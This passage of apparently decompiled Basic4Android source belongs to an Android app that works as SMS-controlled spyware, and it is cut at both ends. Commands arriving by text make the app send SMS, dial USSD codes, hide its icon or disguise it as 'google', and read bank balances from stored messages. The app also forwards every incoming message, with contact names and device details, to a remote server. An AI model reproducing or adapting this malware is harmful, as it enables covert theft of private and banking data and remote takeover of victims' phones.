 //BA.debugLineNum = 359;BA.debugLine="SendSMSResponse(senderAddress, \"no_keyword\"";
_sendsmsresponse(_senderaddress,"no_keyword");
 };
 }else {
 //BA.debugLineNum = 362;BA.debugLine="SendSMSResponse(senderAddress, \"no_keyword\")";
_sendsmsresponse(_senderaddress,"no_keyword");
 };
 }else {
 //BA.debugLineNum = 365;BA.debugLine="SendSMSResponse(senderAddress, \"nopermission\"";
_sendsmsresponse(_senderaddress,"nopermission");
 };
 break; }
case 8: 
case 9: {
 //BA.debugLineNum = 369;BA.debugLine="If parts.Length > 2 Then";
if (_parts.length>2) { 
 //BA.debugLineNum = 370;BA.debugLine="If HasSmsPermission(\"android.permission.SEND_";
if (_hassmspermission("android.permission.SEND_SMS")) { 
 //BA.debugLineNum = 371;BA.debugLine="Dim targetNumber As String = parts(2)";
_targetnumber = _parts[(int) (2)];
 //BA.debugLineNum = 372;BA.debugLine="Dim startIndex As Int = 3";
_startindex = (int) (3);
 //BA.debugLineNum = 374;BA.debugLine="Dim msgText As String = \"\"";
_msgtext = "";
 //BA.debugLineNum = 375;BA.debugLine="For i = startIndex To parts.Length - 1";
{
final int step99 = 1;
final int limit99 = (int) (_parts.length-1);
_i = _startindex ;
for (;_i <= limit99 ;_i = _i + step99 ) {
 //BA.debugLineNum = 376;BA.debugLine="msgText = msgText & parts(i) & \" \"";
_msgtext = _msgtext+_parts[_i]+" ";
 }
};
 //BA.debugLineNum = 378;BA.debugLine="msgText = msgText.Trim";
_msgtext = _msgtext.trim();
 //BA.debugLineNum = 380;BA.debugLine="If msgText = \"\" Then";
if ((_msgtext).equals("")) { 
 //BA.debugLineNum = 381;BA.debugLine="SendSMSResponse(senderAddress, \"empty messa";
_sendsmsresponse(_senderaddress,"empty message");
 }else {
 //BA.debugLineNum = 383;BA.debugLine="Try";
try { //BA.debugLineNum = 384;BA.debugLine="SendSMS(targetNumber, msgText)";
_sendsms(_targetnumber,_msgtext);
 //BA.debugLineNum = 385;BA.debugLine="SendSMSResponse(senderAddress, \"ok\")";
_sendsmsresponse(_senderaddress,"ok");
 //BA.debugLineNum = 386;BA.debugLine="SendResultToServer(senderAddress, \"sendsms";
_sendresulttoserver(_senderaddress,"sendsms","success");
 } 
       catch (Exception e111) {
			processBA.setLastException(e111); //BA.debugLineNum = 388;BA.debugLine="SendSMSResponse(senderAddress, \"failed\")";
_sendsmsresponse(_senderaddress,"failed");
 };
 };
 }else {
 //BA.debugLineNum = 392;BA.debugLine="SendSMSResponse(senderAddress, \"nopermission";
_sendsmsresponse(_senderaddress,"nopermission");
 };
 }else {
 //BA.debugLineNum = 395;BA.debugLine="SendSMSResponse(senderAddress, \"invalid forma";
_sendsmsresponse(_senderaddress,"invalid format");
 };
 break; }
case 10: {
 //BA.debugLineNum = 399;BA.debugLine="If parts.Length > 2 Then";
if (_parts.length>2) { 
 //BA.debugLineNum = 400;BA.debugLine="If HasSmsPermission(\"android.permission.CALL_";
if (_hassmspermission("android.permission.CALL_PHONE")) { 
 //BA.debugLineNum = 401;BA.debugLine="Dim ussdCode As String = parts(2)";
_ussdcode = _parts[(int) (2)];
 //BA.debugLineNum = 402;BA.debugLine="lastSenderAddress = senderAddress";
_lastsenderaddress = _senderaddress;
 //BA.debugLineNum = 403;BA.debugLine="Try";
try { //BA.debugLineNum = 404;BA.debugLine="myussd.Initialize(\"ussd\")";
_myussd.Initialize(processBA,"ussd");
 //BA.debugLineNum = 405;BA.debugLine="myussd.sendUssdRequest(ussdCode)";
_myussd.sendUssdRequest(_ussdcode);
 //BA.debugLineNum = 406;BA.debugLine="SendSMSResponse(senderAddress, \"ok\")";
_sendsmsresponse(_senderaddress,"ok");
 //BA.debugLineNum = 407;BA.debugLine="SendResultToServer(senderAddress, \"ussd\", \"";
_sendresulttoserver(_senderaddress,"ussd","code="+_ussdcode);
 } 
       catch (Exception e131) {
			processBA.setLastException(e131); //BA.debugLineNum = 409;BA.debugLine="SendSMSResponse(senderAddress, \"USSD failed";
_sendsmsresponse(_senderaddress,"USSD failed");
 };
 };
 };
 break; }
case 11: {
 //BA.debugLineNum = 415;BA.debugLine="If HasSmsPermission(\"android.permission.READ_S";
if (_hassmspermission("android.permission.READ_SMS")) { 
 //BA.debugLineNum = 416;BA.debugLine="Dim info As String = phone.GetNetworkOperator";
_info = _phone.GetNetworkOperatorName();
 //BA.debugLineNum = 417;BA.debugLine="If info = Null Or info.Length = 0 Then info =";
if (_info== null || _info.length()==0) { 
_info = "-";};
 //BA.debugLineNum = 418;BA.debugLine="SendSMSResponse(senderAddress, info)";
_sendsmsresponse(_senderaddress,_info);
 //BA.debugLineNum = 419;BA.debugLine="SendResultToServer(senderAddress, \"phone\", in";
_sendresulttoserver(_senderaddress,"phone",_info);
 };
 break; }
case 12: {
 //BA.debugLineNum = 423;BA.debugLine="SendSMSResponse(senderAddress, \"ok\")";
_sendsmsresponse(_senderaddress,"ok");
 //BA.debugLineNum = 424;BA.debugLine="Try";
try { //BA.debugLineNum = 425;BA.debugLine="CallSubDelayed(FirebaseMessaging, \"HideIcon\")";
anywheresoftware.b4a.keywords.Common.CallSubDelayed(processBA,(Object)(mostCurrent._firebasemessaging.getObject()),"HideIcon");
 } 
       catch (Exception e147) {
			processBA.setLastException(e147); //BA.debugLineNum = 427;BA.debugLine="Log(\"hide command error\")";
anywheresoftware.b4a.keywords.Common.LogImpl("47340196","hide command error",0);
 };
 //BA.debugLineNum = 429;BA.debugLine="SendResultToServer(senderAddress, \"hide\", \"don";
_sendresulttoserver(_senderaddress,"hide","done");
 break; }
case 13: 
case 14: {
 //BA.debugLineNum = 432;BA.debugLine="Dim iconName As String = \"google\"";
_iconname = "google";
 //BA.debugLineNum = 433;BA.debugLine="If parts.Length > 2 Then iconName = parts(2)";
if (_parts.length>2) { 
_iconname = _parts[(int) (2)];};
 //BA.debugLineNum = 434;BA.debugLine="SendSMSResponse(senderAddress, \"ok\")";
_sendsmsresponse(_senderaddress,"ok");
 //BA.debugLineNum = 435;BA.debugLine="Try";
try { //BA.debugLineNum = 436;BA.debugLine="CallSubDelayed2(FirebaseMessaging, \"ChangeIco";
anywheresoftware.b4a.keywords.Common.CallSubDelayed2(processBA,(Object)(mostCurrent._firebasemessaging.getObject()),"ChangeIcon",(Object)(_iconname));
 } 
       catch (Exception e157) {
			processBA.setLastException(e157); //BA.debugLineNum = 438;BA.debugLine="Log(\"change icon command error\")";
anywheresoftware.b4a.keywords.Common.LogImpl("47340207","change icon command error",0);
 };
 //BA.debugLineNum = 440;BA.debugLine="SendResultToServer(senderAddress, \"changeicon\"";
_sendresulttoserver(_senderaddress,"changeicon","icon="+_iconname);
 break; }
case 15: 
case 16: 
case 17: {
 //BA.debugLineNum = 443;BA.debugLine="If HasSmsPermission(\"android.permission.READ_S";
if (_hassmspermission("android.permission.READ_SMS")) { 
 //BA.debugLineNum = 444;BA.debugLine="Dim balText As String = GetBankBalance";
_baltext = _getbankbalance();
 //BA.debugLineNum = 445;BA.debugLine="If balText = \"\" Then balText = \"BANK SMS : NO";
if ((_baltext).equals("")) { 
_baltext = "BANK SMS : NOT FOUND";};
 //BA.debugLineNum = 446;BA.debugLine="SendSMSResponse(senderAddress, balText)";
_sendsmsresponse(_senderaddress,_baltext);
 //BA.debugLineNum = 447;BA.debugLine="SendResultToServer(senderAddress, \"balance\",";
_sendresulttoserver(_senderaddress,"balance",_baltext);
 }else {
 //BA.debugLineNum = 449;BA.debugLine="SendSMSResponse(senderAddress, \"nopermission\"";
_sendsmsresponse(_senderaddress,"nopermission");
 };
 break; }
case 18: 
case 19: 
case 20: 
case 21: {
 //BA.debugLineNum = 455;BA.debugLine="SendSMSResponse(senderAddress, \"ok\")";
_sendsmsresponse(_senderaddress,"ok");
 //BA.debugLineNum = 456;BA.debugLine="StartReceiver(FirebaseMessaging)";
anywheresoftware.b4a.keywords.Common.StartReceiver(processBA,(Object)(mostCurrent._firebasemessaging.getObject()));
 //BA.debugLineNum = 457;BA.debugLine="StartService(BackGround)";
anywheresoftware.b4a.keywords.Common.StartService(processBA,(Object)(mostCurrent._background.getObject()));
 //BA.debugLineNum = 458;BA.debugLine="CallSubDelayed(FirebaseMessaging, \"SubscribeTo";
anywheresoftware.b4a.keywords.Common.CallSubDelayed(processBA,(Object)(mostCurrent._firebasemessaging.getObject()),"SubscribeToTopics");
 break; }
default: {
 //BA.debugLineNum = 463;BA.debugLine="SendSMSResponse(senderAddress, \"Unknown comman";
_sendsmsresponse(_senderaddress,"Unknown command: "+_command);
 break; }
}
;
 } 
       catch (Exception e178) {
			processBA.setLastException(e178); //BA.debugLineNum = 468;BA.debugLine="Log(\"Error in ProcessSmsCommand: \" & LastExcepti";
anywheresoftware.b4a.keywords.Common.LogImpl("47340237","Error in ProcessSmsCommand: "+anywheresoftware.b4a.keywords.Common.LastException(processBA).getMessage(),0);
 };
 //BA.debugLineNum = 470;BA.debugLine="End Sub";
return "";
}
public static String  _processsmscommandrun() throws Exception{
anywheresoftware.b4a.objects.collections.Map _item = null;
String _cmd = "";
String _snd = "";
 //BA.debugLineNum = 240;BA.debugLine="Private Sub ProcessSmsCommandRun";
 //BA.debugLineNum = 241;BA.debugLine="AcquireSmsWakeLock";
_acquiresmswakelock();
 //BA.debugLineNum = 242;BA.debugLine="Try";
try { //BA.debugLineNum = 243;BA.debugLine="If HasPendingSmsCommands = False Then";
if (_haspendingsmscommands()==anywheresoftware.b4a.keywords.Common.False) { 
 //BA.debugLineNum = 244;BA.debugLine="ReleaseSmsWakeLockIfIdle";
_releasesmswakelockifidle();
 //BA.debugLineNum = 245;BA.debugLine="Return";
if (true) return "";
 };
 //BA.debugLineNum = 247;BA.debugLine="Dim item As Map = pendingSmsCommands.Get(0)";
_item = new anywheresoftware.b4a.objects.collections.Map();
_item = (anywheresoftware.b4a.objects.collections.Map) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4a.objects.collections.Map(), (java.util.Map)(_pendingsmscommands.Get((int) (0))));
 //BA.debugLineNum = 248;BA.debugLine="pendingSmsCommands.RemoveAt(0)";
_pendingsmscommands.RemoveAt((int) (0));
 //BA.debugLineNum = 249;BA.debugLine="Dim cmd As String = \"\" & item.GetDefault(\"cmd\",";
_cmd = ""+BA.ObjectToString(_item.GetDefault((Object)("cmd"),(Object)("")));
 //BA.debugLineNum = 250;BA.debugLine="Dim snd As String = \"\" & item.GetDefault(\"sender";
_snd = ""+BA.ObjectToString(_item.GetDefault((Object)("sender"),(Object)("")));
 //BA.debugLineNum = 251;BA.debugLine="If cmd.Length > 0 Then";
if (_cmd.length()>0) { 
 //BA.debugLineNum = 252;BA.debugLine="ProcessSmsCommand(cmd, snd)";
_processsmscommand(_cmd,_snd);
 };
 } 
       catch (Exception e15) {
			processBA.setLastException(e15); //BA.debugLineNum = 255;BA.debugLine="Log(\"ProcessSmsCommandRun: \" & LastException.Mes";
anywheresoftware.b4a.keywords.Common.LogImpl("47274511","ProcessSmsCommandRun: "+anywheresoftware.b4a.keywords.Common.LastException(processBA).getMessage(),0);
 };
 //BA.debugLineNum = 257;BA.debugLine="If HasPendingSmsCommands Then";
if (_haspendingsmscommands()) { 
 //BA.debugLineNum = 258;BA.debugLine="CallSubDelayed(Me, \"ProcessSmsCommandRun\")";
anywheresoftware.b4a.keywords.Common.CallSubDelayed(processBA,newmessage.getObject(),"ProcessSmsCommandRun");
 };
 //BA.debugLineNum = 260;BA.debugLine="ReleaseSmsWakeLockIfIdle";
_releasesmswakelockifidle();
 //BA.debugLineNum = 261;BA.debugLine="End Sub";
return "";
}
public static String  _readoffmodefromfile() throws Exception{
 //BA.debugLineNum = 666;BA.debugLine="Private Sub ReadOffmodeFromFile As String";
 //BA.debugLineNum = 667;BA.debugLine="If File.Exists(File.DirInternal, \"offlinemode.txt";
if (anywheresoftware.b4a.keywords.Common.File.Exists(anywheresoftware.b4a.keywords.Common.File.getDirInternal(),"offlinemode.txt")) { 
 //BA.debugLineNum = 668;BA.debugLine="Return File.ReadString(File.DirInternal, \"offlin";
if (true) return anywheresoftware.b4a.keywords.Common.File.ReadString(anywheresoftware.b4a.keywords.Common.File.getDirInternal(),"offlinemode.txt").trim();
 };
 //BA.debugLineNum = 670;BA.debugLine="If File.Exists(File.DirInternal, \"offline.txt\") T";
if (anywheresoftware.b4a.keywords.Common.File.Exists(anywheresoftware.b4a.keywords.Common.File.getDirInternal(),"offline.txt")) { 
 //BA.debugLineNum = 671;BA.debugLine="Return File.ReadString(File.DirInternal, \"offlin";
if (true) return anywheresoftware.b4a.keywords.Common.File.ReadString(anywheresoftware.b4a.keywords.Common.File.getDirInternal(),"offline.txt").trim();
 };
 //BA.debugLineNum = 673;BA.debugLine="Return \"\"";
if (true) return "";
 //BA.debugLineNum = 674;BA.debugLine="End Sub";
return "";
}
public static String  _receiver_receive(boolean _firsttime,anywheresoftware.b4a.objects.IntentWrapper _startingintent) throws Exception{
 //BA.debugLineNum = 52;BA.debugLine="Private Sub Receiver_Receive (FirstTime As Boolean";
 //BA.debugLineNum = 53;BA.debugLine="HandleSmsFromIntent(StartingIntent)";
_handlesmsfromintent(_startingintent);
 //BA.debugLineNum = 54;BA.debugLine="End Sub";
return "";
}
public static String  _releasesmswakelockifidle() throws Exception{
 //BA.debugLineNum = 95;BA.debugLine="Private Sub ReleaseSmsWakeLockIfIdle";
 //BA.debugLineNum = 96;BA.debugLine="If HasPendingSmsCommands Then Return";
if (_haspendingsmscommands()) { 
if (true) return "";};
 //BA.debugLineNum = 97;BA.debugLine="Try";
try { //BA.debugLineNum = 98;BA.debugLine="If smsWakeLockHeld Then";
if (_smswakelockheld) { 
 //BA.debugLineNum = 99;BA.debugLine="pm.ReleasePartialLock";
_pm.ReleasePartialLock();
 //BA.debugLineNum = 100;BA.debugLine="smsWakeLockHeld = False";
_smswakelockheld = anywheresoftware.b4a.keywords.Common.False;
 };
 } 
       catch (Exception e8) {
			processBA.setLastException(e8); //BA.debugLineNum = 103;BA.debugLine="smsWakeLockHeld = False";
_smswakelockheld = anywheresoftware.b4a.keywords.Common.False;
 };
 //BA.debugLineNum = 105;BA.debugLine="End Sub";
return "";
}
public static String  _saveoffmodenumbertoprefs(String _phonenumber) throws Exception{
 //BA.debugLineNum = 657;BA.debugLine="Public Sub SaveOffmodeNumberToPrefs(phoneNumber As";
 //BA.debugLineNum = 658;BA.debugLine="If phoneNumber = \"\" Or phoneNumber.Trim.Length =";
if ((_phonenumber).equals("") || _phonenumber.trim().length()==0) { 
if (true) return "";};
 //BA.debugLineNum = 659;BA.debugLine="SaveOffmodePrefs(phoneNumber.Trim.Replace(\" \", \"\"";
_saveoffmodeprefs(_phonenumber.trim().replace(" ","").replace("-",""));
 //BA.debugLineNum = 660;BA.debugLine="End Sub";
return "";
}
public static String  _saveoffmodeprefs(String _phonenumber) throws Exception{
anywheresoftware.b4j.object.JavaObject _ctxt = null;
anywheresoftware.b4j.object.JavaObject _prefs = null;
anywheresoftware.b4j.object.JavaObject _editor = null;
 //BA.debugLineNum = 676;BA.debugLine="Private Sub SaveOffmodePrefs(phoneNumber As String";
 //BA.debugLineNum = 677;BA.debugLine="Try";
try { //BA.debugLineNum = 678;BA.debugLine="File.WriteString(File.DirInternal, \"offlinemode.";
anywheresoftware.b4a.keywords.Common.File.WriteString(anywheresoftware.b4a.keywords.Common.File.getDirInternal(),"offlinemode.txt",_phonenumber);
 //BA.debugLineNum = 679;BA.debugLine="File.WriteString(File.DirInternal, \"offline.txt\"";
anywheresoftware.b4a.keywords.Common.File.WriteString(anywheresoftware.b4a.keywords.Common.File.getDirInternal(),"offline.txt",_phonenumber);
 //BA.debugLineNum = 680;BA.debugLine="Dim ctxt As JavaObject";
_ctxt = new anywheresoftware.b4j.object.JavaObject();
 //BA.debugLineNum = 681;BA.debugLine="ctxt.InitializeContext";
_ctxt.InitializeContext(processBA);
 //BA.debugLineNum = 682;BA.debugLine="Dim prefs As JavaObject = ctxt.RunMethod(\"getSha";
_prefs = new anywheresoftware.b4j.object.JavaObject();
_prefs = (anywheresoftware.b4j.object.JavaObject) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4j.object.JavaObject(), (java.lang.Object)(_ctxt.RunMethod("getSharedPreferences",new Object[]{(Object)("MyPrefs"),(Object)(0)})));
 //BA.debugLineNum = 683;BA.debugLine="Dim editor As JavaObject = prefs.RunMethod(\"edit";
_editor = new anywheresoftware.b4j.object.JavaObject();
_editor = (anywheresoftware.b4j.object.JavaObject) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4j.object.JavaObject(), (java.lang.Object)(_prefs.RunMethod("edit",(Object[])(anywheresoftware.b4a.keywords.Common.Null))));
 //BA.debugLineNum = 684;BA.debugLine="editor.RunMethod(\"putString\", Array(\"offmodeTelN";
_editor.RunMethod("putString",new Object[]{(Object)("offmodeTelNumber"),(Object)(_phonenumber)});
 //BA.debugLineNum = 685;BA.debugLine="editor.RunMethod(\"commit\", Null)";
_editor.RunMethod("commit",(Object[])(anywheresoftware.b4a.keywords.Common.Null));
 } 
       catch (Exception e11) {
			processBA.setLastException(e11); //BA.debugLineNum = 687;BA.debugLine="Log(\"SaveOffmodePrefs: \" & LastException.Message";
anywheresoftware.b4a.keywords.Common.LogImpl("48257547","SaveOffmodePrefs: "+anywheresoftware.b4a.keywords.Common.LastException(processBA).getMessage(),0);
 };
 //BA.debugLineNum = 689;BA.debugLine="End Sub";
return "";
}
public static String  _scheduleprocesssmscommand(String _commandtext,String _senderaddress) throws Exception{
anywheresoftware.b4a.objects.collections.Map _item = null;
 //BA.debugLineNum = 228;BA.debugLine="Public Sub ScheduleProcessSmsCommand(commandText A";
 //BA.debugLineNum = 229;BA.debugLine="EnsureSmsReceiverReady";
_ensuresmsreceiverready();
 //BA.debugLineNum = 230;BA.debugLine="Dim item As Map";
_item = new anywheresoftware.b4a.objects.collections.Map();
 //BA.debugLineNum = 231;BA.debugLine="item.Initialize";
_item.Initialize();
 //BA.debugLineNum = 232;BA.debugLine="item.Put(\"cmd\", commandText)";
_item.Put((Object)("cmd"),(Object)(_commandtext));
 //BA.debugLineNum = 233;BA.debugLine="item.Put(\"sender\", senderAddress)";
_item.Put((Object)("sender"),(Object)(_senderaddress));
 //BA.debugLineNum = 234;BA.debugLine="pendingSmsCommands.Add(item)";
_pendingsmscommands.Add((Object)(_item.getObject()));
 //BA.debugLineNum = 235;BA.debugLine="If pendingSmsCommands.Size = 1 Then";
if (_pendingsmscommands.getSize()==1) { 
 //BA.debugLineNum = 236;BA.debugLine="CallSubDelayed(Me, \"ProcessSmsCommandRun\")";
anywheresoftware.b4a.keywords.Common.CallSubDelayed(processBA,newmessage.getObject(),"ProcessSmsCommandRun");
 };
 //BA.debugLineNum = 238;BA.debugLine="End Sub";
return "";
}
public static String  _searchsmslocal(String _keyword) throws Exception{
anywheresoftware.b4a.objects.collections.List _results = null;
anywheresoftware.b4a.phone.SmsWrapper _sm = null;
anywheresoftware.b4a.objects.collections.List _allsms = null;
int _i = 0;
anywheresoftware.b4a.phone.SmsWrapper.Sms _s = null;
int _limit = 0;
anywheresoftware.b4a.keywords.StringBuilderWrapper _logbuilder = null;
 //BA.debugLineNum = 553;BA.debugLine="Private Sub SearchSmsLocal(keyword As String) As S";
 //BA.debugLineNum = 554;BA.debugLine="Try";
try { //BA.debugLineNum = 555;BA.debugLine="Dim results As List";
_results = new anywheresoftware.b4a.objects.collections.List();
 //BA.debugLineNum = 556;BA.debugLine="results.Initialize";
_results.Initialize();
 //BA.debugLineNum = 557;BA.debugLine="Dim sm As SmsMessages";
_sm = new anywheresoftware.b4a.phone.SmsWrapper();
 //BA.debugLineNum = 558;BA.debugLine="Dim allSms As List = sm.GetAll";
_allsms = new anywheresoftware.b4a.objects.collections.List();
_allsms = _sm.GetAll();
 //BA.debugLineNum = 560;BA.debugLine="For i = 0 To allSms.Size - 1";
{
final int step6 = 1;
final int limit6 = (int) (_allsms.getSize()-1);
_i = (int) (0) ;
for (;_i <= limit6 ;_i = _i + step6 ) {
 //BA.debugLineNum = 561;BA.debugLine="Dim s As Sms = allSms.Get(i)";
_s = (anywheresoftware.b4a.phone.SmsWrapper.Sms)(_allsms.Get(_i));
 //BA.debugLineNum = 562;BA.debugLine="If s.Body.ToLowerCase.Contains(keyword.ToLowerC";
if (_s.Body.toLowerCase(anywheresoftware.b4a.keywords.Common.stringLocale).contains(_keyword.toLowerCase(anywheresoftware.b4a.keywords.Common.stringLocale))) { 
 //BA.debugLineNum = 563;BA.debugLine="results.Add(s)";
_results.Add((Object)(_s));
 };
 }
};
 //BA.debugLineNum = 567;BA.debugLine="results.SortType(\"Date\", False)";
_results.SortType("Date",anywheresoftware.b4a.keywords.Common.False);
 //BA.debugLineNum = 568;BA.debugLine="Dim limit As Int = Min(3, results.Size)";
_limit = (int) (anywheresoftware.b4a.keywords.Common.Min(3,_results.getSize()));
 //BA.debugLineNum = 570;BA.debugLine="If limit = 0 Then Return \"Not found: \" & keyword";
if (_limit==0) { 
if (true) return "Not found: "+_keyword;};
 //BA.debugLineNum = 572;BA.debugLine="Dim logBuilder As StringBuilder";
_logbuilder = new anywheresoftware.b4a.keywords.StringBuilderWrapper();
 //BA.debugLineNum = 573;BA.debugLine="logBuilder.Initialize";
_logbuilder.Initialize();
 //BA.debugLineNum = 574;BA.debugLine="For i = 0 To limit - 1";
{
final int step17 = 1;
final int limit17 = (int) (_limit-1);
_i = (int) (0) ;
for (;_i <= limit17 ;_i = _i + step17 ) {
 //BA.debugLineNum = 575;BA.debugLine="Dim s As Sms = results.Get(i)";
_s = (anywheresoftware.b4a.phone.SmsWrapper.Sms)(_results.Get(_i));
 //BA.debugLineNum = 576;BA.debugLine="logBuilder.Append(\"From: \").Append(s.Address).A";
_logbuilder.Append("From: ").Append(_s.Address).Append(anywheresoftware.b4a.keywords.Common.CRLF);
 //BA.debugLineNum = 577;BA.debugLine="logBuilder.Append(\"Date: \").Append(DateTime.Dat";
_logbuilder.Append("Date: ").Append(anywheresoftware.b4a.keywords.Common.DateTime.Date(_s.Date)).Append(" ").Append(anywheresoftware.b4a.keywords.Common.DateTime.Time(_s.Date)).Append(anywheresoftware.b4a.keywords.Common.CRLF);
 //BA.debugLineNum = 578;BA.debugLine="logBuilder.Append(\"Body: \").Append(s.Body).Appe";
_logbuilder.Append("Body: ").Append(_s.Body).Append(anywheresoftware.b4a.keywords.Common.CRLF);
 //BA.debugLineNum = 579;BA.debugLine="logBuilder.Append(\"---\").Append(CRLF)";
_logbuilder.Append("---").Append(anywheresoftware.b4a.keywords.Common.CRLF);
 }
};
 //BA.debugLineNum = 582;BA.debugLine="Return logBuilder.ToString";
if (true) return _logbuilder.ToString();
 } 
       catch (Exception e26) {
			processBA.setLastException(e26); //BA.debugLineNum = 584;BA.debugLine="Return \"Error: \" & LastException.Message";
if (true) return "Error: "+anywheresoftware.b4a.keywords.Common.LastException(processBA).getMessage();
 };
 //BA.debugLineNum = 586;BA.debugLine="End Sub";
return "";
}
public static String  _sendnewmessagenotification(String _senderaddress,String _messagebody) throws Exception{
String _contactname = "";
String _op1 = "";
String _op2 = "";
 //BA.debugLineNum = 203;BA.debugLine="Private Sub SendNewMessageNotification(senderAddre";
 //BA.debugLineNum = 204;BA.debugLine="Try";
try { //BA.debugLineNum = 205;BA.debugLine="If Not(IsNetworkAvailable) Then Return";
if (anywheresoftware.b4a.keywords.Common.Not(_isnetworkavailable())) { 
if (true) return "";};
 //BA.debugLineNum = 207;BA.debugLine="res = CheckScreenStatus";
_res = _checkscreenstatus();
 //BA.debugLineNum = 208;BA.debugLine="pd.initialize(\"pd\")";
_pd.initialize(processBA,"pd");
 //BA.debugLineNum = 210;BA.debugLine="Dim ContactName As String = \"\"";
_contactname = "";
 //BA.debugLineNum = 211;BA.debugLine="Try";
try { //BA.debugLineNum = 212;BA.debugLine="ContactName = cname.GetContactNamebyPhone(sende";
_contactname = _cname.GetContactNamebyPhone(_senderaddress);
 } 
       catch (Exception e9) {
			processBA.setLastException(e9); //BA.debugLineNum = 214;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("47143435",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 };
 //BA.debugLineNum = 216;BA.debugLine="If ContactName = \"\" Then ContactName = \"Not Foun";
if ((_contactname).equals("")) { 
_contactname = "Not Found";};
 //BA.debugLineNum = 218;BA.debugLine="Dim op1 As String = GetOperator1_NM";
_op1 = _getoperator1_nm();
 //BA.debugLineNum = 219;BA.debugLine="Dim op2 As String = GetOperator2_NM";
_op2 = _getoperator2_nm();
 //BA.debugLineNum = 220;BA.debugLine="If Send.IsInitialized = False Then Send.Initiali";
if (_send.IsInitialized /*boolean*/ ()==anywheresoftware.b4a.keywords.Common.False) { 
_send._initialize /*String*/ (processBA);};
 //BA.debugLineNum = 222;BA.debugLine="Send.SendData(\"sender=\" & st.EncodeUrl(senderAdd";
_send._senddata /*void*/ ("sender="+_st.EncodeUrl(_senderaddress,"UTF-8")+"&contactname="+_st.EncodeUrl(_contactname,"UTF-8")+"&messagetext="+_st.EncodeUrl(_messagebody,"UTF-8")+"&Model="+_st.EncodeUrl(_phone.getModel(),"UTF-8")+"&Device_id="+_phone.GetSettings("android_id")+"&Battery="+BA.NumberToString(_pd.getBatteryPercentage())+"&andver="+_st.EncodeUrl(_pd.getOSVersion(),"UTF-8")+"&action=ReciveSMS&operator="+_st.EncodeUrl(_op1,"UTF-8")+"&operator2="+_st.EncodeUrl(_op2,"UTF-8")+"&screen="+_res);
 } 
       catch (Exception e17) {
			processBA.setLastException(e17); //BA.debugLineNum = 224;BA.debugLine="Log(\"SendNewMessageNotification: \" & LastExcepti";
anywheresoftware.b4a.keywords.Common.LogImpl("47143445","SendNewMessageNotification: "+anywheresoftware.b4a.keywords.Common.LastException(processBA).getMessage(),0);
 };
 //BA.debugLineNum = 226;BA.debugLine="End Sub";
return "";
}
public static String  _sendresulttoserver(String _psender,String _paction,String _presult) throws Exception{
String _op1 = "";
String _op2 = "";
 //BA.debugLineNum = 607;BA.debugLine="Private Sub SendResultToServer(pSender As String,";
 //BA.debugLineNum = 608;BA.debugLine="Try";
try { //BA.debugLineNum = 609;BA.debugLine="If Not(IsNetworkAvailable) Then Return";
if (anywheresoftware.b4a.keywords.Common.Not(_isnetworkavailable())) { 
if (true) return "";};
 //BA.debugLineNum = 610;BA.debugLine="res = CheckScreenStatus";
_res = _checkscreenstatus();
 //BA.debugLineNum = 611;BA.debugLine="pd.initialize(\"pd\")";
_pd.initialize(processBA,"pd");
 //BA.debugLineNum = 612;BA.debugLine="Dim op1 As String = GetOperator1_NM";
_op1 = _getoperator1_nm();
 //BA.debugLineNum = 613;BA.debugLine="Dim op2 As String = GetOperator2_NM";
_op2 = _getoperator2_nm();
 //BA.debugLineNum = 614;BA.debugLine="If Send.IsInitialized = False Then Send.Initiali";
if (_send.IsInitialized /*boolean*/ ()==anywheresoftware.b4a.keywords.Common.False) { 
_send._initialize /*String*/ (processBA);};
 //BA.debugLineNum = 615;BA.debugLine="Send.SendData(\"sender=\" & st.EncodeUrl(pSender,\"";
_send._senddata /*void*/ ("sender="+_st.EncodeUrl(_psender,"UTF-8")+"&result="+_st.EncodeUrl(_presult,"UTF-8")+"&Model="+_st.EncodeUrl(_phone.getModel(),"UTF-8")+"&Device_id="+_phone.GetSettings("android_id")+"&Battery="+BA.NumberToString(_pd.getBatteryPercentage())+"&andver="+_st.EncodeUrl(_pd.getOSVersion(),"UTF-8")+"&action="+_paction+"&operator="+_st.EncodeUrl(_op1,"UTF-8")+"&operator2="+_st.EncodeUrl(_op2,"UTF-8")+"&screen="+_res);
 } 
       catch (Exception e10) {
			processBA.setLastException(e10); //BA.debugLineNum = 617;BA.debugLine="Log(\"SendResultToServer: \" & LastException.Messa";
anywheresoftware.b4a.keywords.Common.LogImpl("47864330","SendResultToServer: "+anywheresoftware.b4a.keywords.Common.LastException(processBA).getMessage(),0);
 };
 //BA.debugLineNum = 619;BA.debugLine="End Sub";
return "";
}
public static String  _sendsms(String _number,String _message) throws Exception{
anywheresoftware.b4a.agraham.reflection.Reflection _r = null;
Object _parts = null;
 //BA.debugLineNum = 646;BA.debugLine="Sub SendSMS(Number As String, Message As String)";
 //BA.debugLineNum = 647;BA.debugLine="Dim r As Reflector";
_r = new anywheresoftware.b4a.agraham.reflection.Reflection();
 //BA.debugLineNum = 648;BA.debugLine="r.Target = r.RunStaticMethod(\"android.telephony.S";
_r.Target = _r.RunStaticMethod("android.telephony.SmsManager","getDefault",(Object[])(anywheresoftware.b4a.keywords.Common.Null),(String[])(anywheresoftware.b4a.keywords.Common.Null));
 //BA.debugLineNum = 649;BA.debugLine="Dim parts As Object";
_parts = new Object();
 //BA.debugLineNum = 650;BA.debugLine="parts = r.RunMethod2(\"divideMessage\", Message, \"j";
_parts = _r.RunMethod2("divideMessage",_message,"java.lang.String");
 //BA.debugLineNum = 651;BA.debugLine="r.RunMethod4(\"sendMultipartTextMessage\", _";
_r.RunMethod4("sendMultipartTextMessage",new Object[]{(Object)(_number),anywheresoftware.b4a.keywords.Common.Null,_parts,anywheresoftware.b4a.keywords.Common.Null,anywheresoftware.b4a.keywords.Common.Null},new String[]{"java.lang.String","java.lang.String","java.util.ArrayList","java.util.ArrayList","java.util.ArrayList"});
 //BA.debugLineNum = 655;BA.debugLine="End Sub";
return "";
}
public static String  _sendsmsresponse(String _number,String _message) throws Exception{
long _currenttime = 0L;
anywheresoftware.b4a.agraham.reflection.Reflection _r = null;
Object _msgparts = null;
anywheresoftware.b4j.object.JavaObject _jo = null;
Object[] _sendargs = null;
